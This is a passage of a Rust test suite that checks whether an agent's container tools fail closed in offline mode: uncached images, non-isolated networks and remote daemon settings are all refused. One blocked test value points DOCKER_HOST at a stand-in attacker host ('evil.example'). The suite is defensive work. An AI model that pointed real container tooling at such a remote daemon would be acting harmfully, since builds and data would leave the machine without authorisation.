                vec!["docker:image inspect -- registry.example.com/uncached/base:9.9"],
                "`docker build` must NOT be invoked when `image inspect` reports missing FROM image: {log_after_b}"
            );

            // Case C: Cached `FROM`, `FROM scratch`, but uncached `COPY --from=external:tag` fails closed BEFORE `podman build`.
            std::fs::write(&argv_log, "").unwrap();
            std::fs::write(
                ws_dir.join("Dockerfile"),
                "FROM alpine:3.20 AS builder\nRUN echo ok\nFROM scratch\nCOPY --from=builder /etc/hosts /hosts\nCOPY --from=uncached-ext:4.2 /bin/tool /tool\n",
            )
            .unwrap();
            let missing_copy_err = ContainerBuild
                .execute(json!({
                    "tag": "local:uncached-copy",
                    "path": ".",
                    "runtime": "podman"
                }))
                .await
                .expect_err("uncached COPY --from external image must fail closed in --offline mode");
            assert!(
                missing_copy_err.to_string().contains("offline_egress_blocked")
                    && missing_copy_err.to_string().contains("uncached-ext:4.2"),
                "unexpected error: {missing_copy_err}"
            );
            let log_after_c = std::fs::read_to_string(&argv_log).unwrap();
            assert_eq!(
                log_after_c.lines().collect::<Vec<_>>(),
                vec![
                    "podman:image inspect -- alpine:3.20",
                    "podman:image inspect -- uncached-ext:4.2",
                ],
                "`podman build` must NOT run when `COPY --from=` image is missing locally: {log_after_c}"
            );

            // Case D: All external images (`FROM` via `build_args` override + `COPY --from=local-helper:1.0`,
            //         plus internal `AS builder`, `COPY --from=0`, and `FROM scratch`) exist locally -> proceeds with `--network=none --pull=false`.
            std::fs::write(&argv_log, "").unwrap();
            std::fs::write(
                ws_dir.join("Dockerfile"),
                "ARG VER=3.19\nFROM alpine:${VER} AS builder\nRUN echo built\nFROM scratch\nCOPY --from=builder /etc/hosts /hosts\nCOPY --from=0 /etc/resolv.conf /resolv.conf\nCOPY --from=local-helper:1.0 /bin/helper /helper\n",
            )
            .unwrap();
            let ok_res = ContainerBuild
                .execute(json!({
                    "tag": "local:verified-offline",
                    "path": ".",
                    "build_args": { "VER": "3.20" },
                    "runtime": "docker"
                }))
                .await
                .expect("locally cached base images must allow offline container_build");
            assert_eq!(ok_res["success"], true);

            let log_after_d = std::fs::read_to_string(&argv_log).unwrap();
            let d_lines: Vec<&str> = log_after_d.lines().collect();
            assert_eq!(d_lines.len(), 3, "unexpected invocations: {log_after_d}");
            assert_eq!(d_lines[0], "docker:image inspect -- alpine:3.20");
            assert_eq!(d_lines[1], "docker:image inspect -- local-helper:1.0");
            assert!(
                d_lines[2].starts_with("docker:build -t local:verified-offline")
                    && d_lines[2].contains("--network=none")
                    && d_lines[2].contains("--pull=false")
                    && d_lines[2].contains("--build-arg VER=3.20"),
                "expected docker build with `--network=none --pull=false`: {}",
                d_lines[2]
            );

            // Case E: Ordinary online mode (`offline_mode == false`) skips offline base-image
            //         pre-inspection and allows custom `DOCKER_CONTEXT` / remote `FROM` images
            //         with zero false positives.
            {
                let _online = crate::boot::offline_fallback::ScopedProcessOfflineMode::enter(false);
                _env.set("DOCKER_CONTEXT", "custom");
                std::fs::write(&argv_log, "").unwrap();
                std::fs::write(
                    ws_dir.join("Dockerfile"),
                    "FROM registry.example.com/uncached/online-base:latest\nRUN echo online_ok\n",
                )
                .unwrap();
                let online_res = ContainerBuild
                    .execute(json!({
                        "tag": "online:normal-build",
                        "path": ".",
                        "runtime": "docker"
                    }))
                    .await
                    .expect("online container_build must succeed even with uncached base image and DOCKER_CONTEXT=custom");
                assert_eq!(online_res["success"], true);
                let log_after_e = std::fs::read_to_string(&argv_log).unwrap();
                let e_lines: Vec<&str> = log_after_e.lines().collect();
                assert_eq!(
                    e_lines.len(),
                    1,
                    "online container_build must not pre-inspect base images: {log_after_e}"
                );
                assert!(
                    e_lines[0].starts_with("docker:build -t online:normal-build")
                        && !e_lines[0].contains("--network=none")
                        && !e_lines[0].contains("--pull=false"),
                    "online container_build must not force offline flags: {}",
                    e_lines[0]
                );
                _env.remove("DOCKER_CONTEXT");
            }
        })
        .await;
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn verify_offline_container_network_none_allows_only_strict_none_and_blocks_bridge_host_secondary_networks_and_remote_daemon_env(
    ) {
        use std::os::unix::fs::PermissionsExt;

        let env_guard = crate::test_support::EnvGuard::capture(&[
            "PATH",
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ]);
        for k in [
            "DOCKER_HOST",
            "DOCKER_CONTEXT",
            "CONTAINER_HOST",
            "CONTAINER_CONNECTION",
        ] {
            env_guard.remove(k);
        }
        let _offline = crate::boot::offline_fallback::ScopedProcessOfflineMode::enter(true);

        let tmp = tempfile::tempdir().unwrap();
        let ws_dir = tmp.path().join("ws");
        let bin_dir = tmp.path().join("bin");
        std::fs::create_dir_all(&ws_dir).unwrap();
        std::fs::create_dir_all(&bin_dir).unwrap();
        std::fs::write(ws_dir.join("Dockerfile"), "FROM alpine:3.20\nRUN echo ok\n").unwrap();

        let inspect_out_file = tmp.path().join("inspect_out.txt");
        let inspect_rc_file = tmp.path().join("inspect_rc.txt");
        std::fs::write(&inspect_out_file, "none|\n").unwrap();
        std::fs::write(&inspect_rc_file, "0").unwrap();

        let mock_docker = bin_dir.join("docker");
        let script = format!(
            "#!/bin/sh\nif [ \"$1\" = \"--version\" ] || [ \"$1\" = \"info\" ]; then\n  echo \"Docker version 27.0.0\"\n  exit 0\nfi\nif [ \"$1\" = \"container\" ] && [ \"$2\" = \"inspect\" ]; then\n  rc=$(cat \"{}\")\n  if [ \"$rc\" != \"0\" ]; then\n    echo \"Error: No such container\" >&2\n    exit \"$rc\"\n  fi\n  cat \"{}\"\n  exit 0\nfi\nif [ \"$1\" = \"image\" ] && [ \"$2\" = \"inspect\" ]; then\n  echo '[{{\"Id\":\"sha256:local\"}}]'\n  exit 0\nfi\nif [ \"$1\" = \"ps\" ]; then\n  printf 'abc123def456\\talpine:3.20\\t\"sh\"\\t1s ago\\tUp 1s\\t\\toffline_exec_test_ctr\\n'\n  exit 0\nfi\nif [ \"$1\" = \"exec\" ]; then\n  echo \"exec-ok\"\n  exit 0\nfi\necho \"Successfully built deadbeef1234\"\nexit 0\n",
            inspect_rc_file.display(),
            inspect_out_file.display()
        );
        std::fs::write(&mock_docker, script).unwrap();
        let mut perms = std::fs::metadata(&mock_docker).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&mock_docker, perms).unwrap();

        let orig_path = std::env::var_os("PATH").unwrap_or_default();
        let joined = std::env::join_paths(
            std::iter::once(bin_dir.clone()).chain(std::env::split_paths(&orig_path)),
        )
        .unwrap();
        env_guard.set("PATH", &joined);

        // Register a session-owned container in `ResourceRegistry::global()` (in-memory under
        // `cfg(test)`) and release it deterministically on drop so `ContainerExec::execute`
        // tests the full public entrypoint cleanly.
        let (owner_task, _) = crate::resources::context::current_owner();
        let global_reg = crate::resources::ResourceRegistry::global();
        let entry_id = global_reg
            .register(crate::resources::NewResource::new(
                crate::resources::ResourceKind::Container,
                crate::resources::ResourceHandle::Container {
                    runtime: "docker".to_string(),
                    id: "fedcba9876543210fedcba9876543210".to_string(),
                    task_label: owner_task,
                    run_label: None,
                },
                "alpine:3.20 offline_exec_test_ctr",
            ))
            .unwrap();
        struct ReleaseGlobalEntryOnDrop(String);
        impl Drop for ReleaseGlobalEntryOnDrop {
            fn drop(&mut self) {
                let id = self.0.clone();
                crate::resources::ResourceRegistry::global()
                    .release_where("unit test cleanup", |r| r.id == id);
            }
        }
        let _cleanup = ReleaseGlobalEntryOnDrop(entry_id);

        let root = crate::tools::workspace_root::WorkspaceRoot::fixed(ws_dir.clone());
        crate::tools::workspace_root::scope(root, async {
            // 1. Strict `--network=none` outputs (`"none|"` and `"none|none,"`) MUST succeed
            //    for both `verify_offline_container_network_none` and `ContainerExec::execute`.
            for strict_none_out in ["none|\n", "none|none,\n"] {
                std::fs::write(&inspect_rc_file, "0").unwrap();
                std::fs::write(&inspect_out_file, strict_none_out).unwrap();

                verify_offline_container_network_none(
                    ContainerRuntime::Docker,
                    "offline_exec_test_ctr",
                )
                .await
                .unwrap_or_else(|e| {
                    panic!(
                        "verify_offline_container_network_none must allow `{}`: {e}",
                        strict_none_out.trim()
                    )
                });

                let exec_res = ContainerExec
                    .execute(json!({
                        "container": "offline_exec_test_ctr",
                        "command": ["echo", "hello"],
                        "runtime": "docker"
                    }))
                    .await
                    .unwrap_or_else(|e| {
                        panic!(
                            "ContainerExec::execute must allow `{}`: {e}",
                            strict_none_out.trim()
                        )
                    });
                assert_eq!(exec_res["success"], true);
                assert_eq!(exec_res["stdout"].as_str().unwrap_or("").trim(), "exec-ok");
            }

            // 2. Non-isolated modes (`"bridge|bridge,"`, `"host|host,"`, secondary attached
            //    network `"none|none,bridge,"`) and non-zero inspect exit MUST fail closed
            //    with `offline_egress_blocked`.
            for (rc, bad_inspect) in [
                ("0", "bridge|bridge,\n"),
                ("0", "host|host,\n"),
                ("0", "none|none,bridge,\n"),
                ("1", ""),
            ] {
                std::fs::write(&inspect_rc_file, rc).unwrap();
                std::fs::write(&inspect_out_file, bad_inspect).unwrap();

                let direct_err = verify_offline_container_network_none(
                    ContainerRuntime::Docker,
                    "offline_exec_test_ctr",
                )
                .await
                .expect_err(&format!(
                    "verify_offline_container_network_none must refuse rc={rc} out={:?}",
                    bad_inspect.trim()
                ));
                assert!(
                    direct_err.to_string().contains("offline_egress_blocked"),
                    "expected offline_egress_blocked, got: {direct_err}"
                );

                let exec_err = ContainerExec
                    .execute(json!({
                        "container": "offline_exec_test_ctr",
                        "command": ["echo", "nope"],
                        "runtime": "docker"
                    }))
                    .await
                    .expect_err(&format!(
                        "ContainerExec::execute must refuse rc={rc} out={:?}",
                        bad_inspect.trim()
                    ));
                assert!(
                    exec_err.to_string().contains("offline_egress_blocked"),
                    "expected offline_egress_blocked, got: {exec_err}"
                );
            }

            // Restore strict `"none|none,"` inspect output before testing daemon env gates.
            std::fs::write(&inspect_rc_file, "0").unwrap();
            std::fs::write(&inspect_out_file, "none|none,\n").unwrap();

            // 3a. Remote `DOCKER_HOST`, `DOCKER_CONTEXT`, `CONTAINER_HOST`, and
            //     `CONTAINER_CONNECTION` MUST refuse `ContainerExec`, `ContainerList`,
            //     and `ContainerBuild` with `offline_egress_blocked` under `--offline`.
            for (bad_key, bad_val) in [
                ("DOCKER_HOST", "tcp://evil.example:2375"),
                ("DOCKER_CONTEXT", "prod-remote"),
                ("CONTAINER_HOST", "ssh://remote.example:22"),
                ("CONTAINER_CONNECTION", "prod-remote"),
            ] {
                for k in [
                    "DOCKER_HOST",
                    "DOCKER_CONTEXT",
                    "CONTAINER_HOST",
                    "CONTAINER_CONNECTION",
                ] {
                    env_guard.remove(k);
                }
                env_guard.set(bad_key, bad_val);

                let exec_err = ContainerExec
                    .execute(json!({
                        "container": "offline_exec_test_ctr",
                        "command": ["echo", "nope"],
                        "runtime": "docker"
                    }))
                    .await
                    .expect_err(&format!(
                        "ContainerExec must fail closed under --offline when {bad_key}={bad_val}"
                    ));
                assert!(
                    exec_err.to_string().contains("offline_egress_blocked"),
                    "{bad_key}={bad_val} ContainerExec err: {exec_err}"
                );

                let list_err = ContainerList
                    .execute(json!({ "runtime": "docker" }))
                    .await
                    .expect_err(&format!(
                        "ContainerList must fail closed under --offline when {bad_key}={bad_val}"
                    ));
                assert!(
                    list_err.to_string().contains("offline_egress_blocked"),
                    "{bad_key}={bad_val} ContainerList err: {list_err}"
                );

                let build_err = ContainerBuild
                    .execute(json!({
                        "tag": "local:blocked-env",
                        "path": ".",
                        "runtime": "docker"
                    }))
                    .await
                    .expect_err(&format!(
                        "ContainerBuild must fail closed under --offline when {bad_key}={bad_val}"
                    ));
                assert!(
                    build_err.to_string().contains("offline_egress_blocked"),
                    "{bad_key}={bad_val} ContainerBuild err: {build_err}"
                );
            }

            // 3b. Local/loopback `DOCKER_HOST` (`unix:///var/run/docker.sock`,
            //     `tcp://127.0.0.1:2375`) and `DOCKER_CONTEXT=default` MUST remain allowed!
            for (ok_key, ok_val) in [
                ("DOCKER_HOST", "unix:///var/run/docker.sock"),
                ("DOCKER_HOST", "tcp://127.0.0.1:2375"),
                ("DOCKER_CONTEXT", "default"),
            ] {
                for k in [
                    "DOCKER_HOST",
                    "DOCKER_CONTEXT",
                    "CONTAINER_HOST",
                    "CONTAINER_CONNECTION",
                ] {
                    env_guard.remove(k);
                }
                env_guard.set(ok_key, ok_val);

                let exec_ok = ContainerExec
                    .execute(json!({
                        "container": "offline_exec_test_ctr",
                        "command": ["echo", "ok"],
                        "runtime": "docker"
                    }))
                    .await
                    .unwrap_or_else(|e| panic!("ContainerExec must allow {ok_key}={ok_val}: {e}"));
                assert_eq!(exec_ok["success"], true);

                let list_ok = ContainerList
                    .execute(json!({ "runtime": "docker" }))
                    .await
                    .unwrap_or_else(|e| panic!("ContainerList must allow {ok_key}={ok_val}: {e}"));
                assert_eq!(list_ok["success"], true);

                let build_ok = ContainerBuild
                    .execute(json!({
                        "tag": "local:allowed-env",
                        "path": ".",
                        "runtime": "docker"
                    }))
                    .await
                    .unwrap_or_else(|e| panic!("ContainerBuild must allow {ok_key}={ok_val}: {e}"));
                assert_eq!(build_ok["success"], true);
            }
        })
        .await;
    }
}
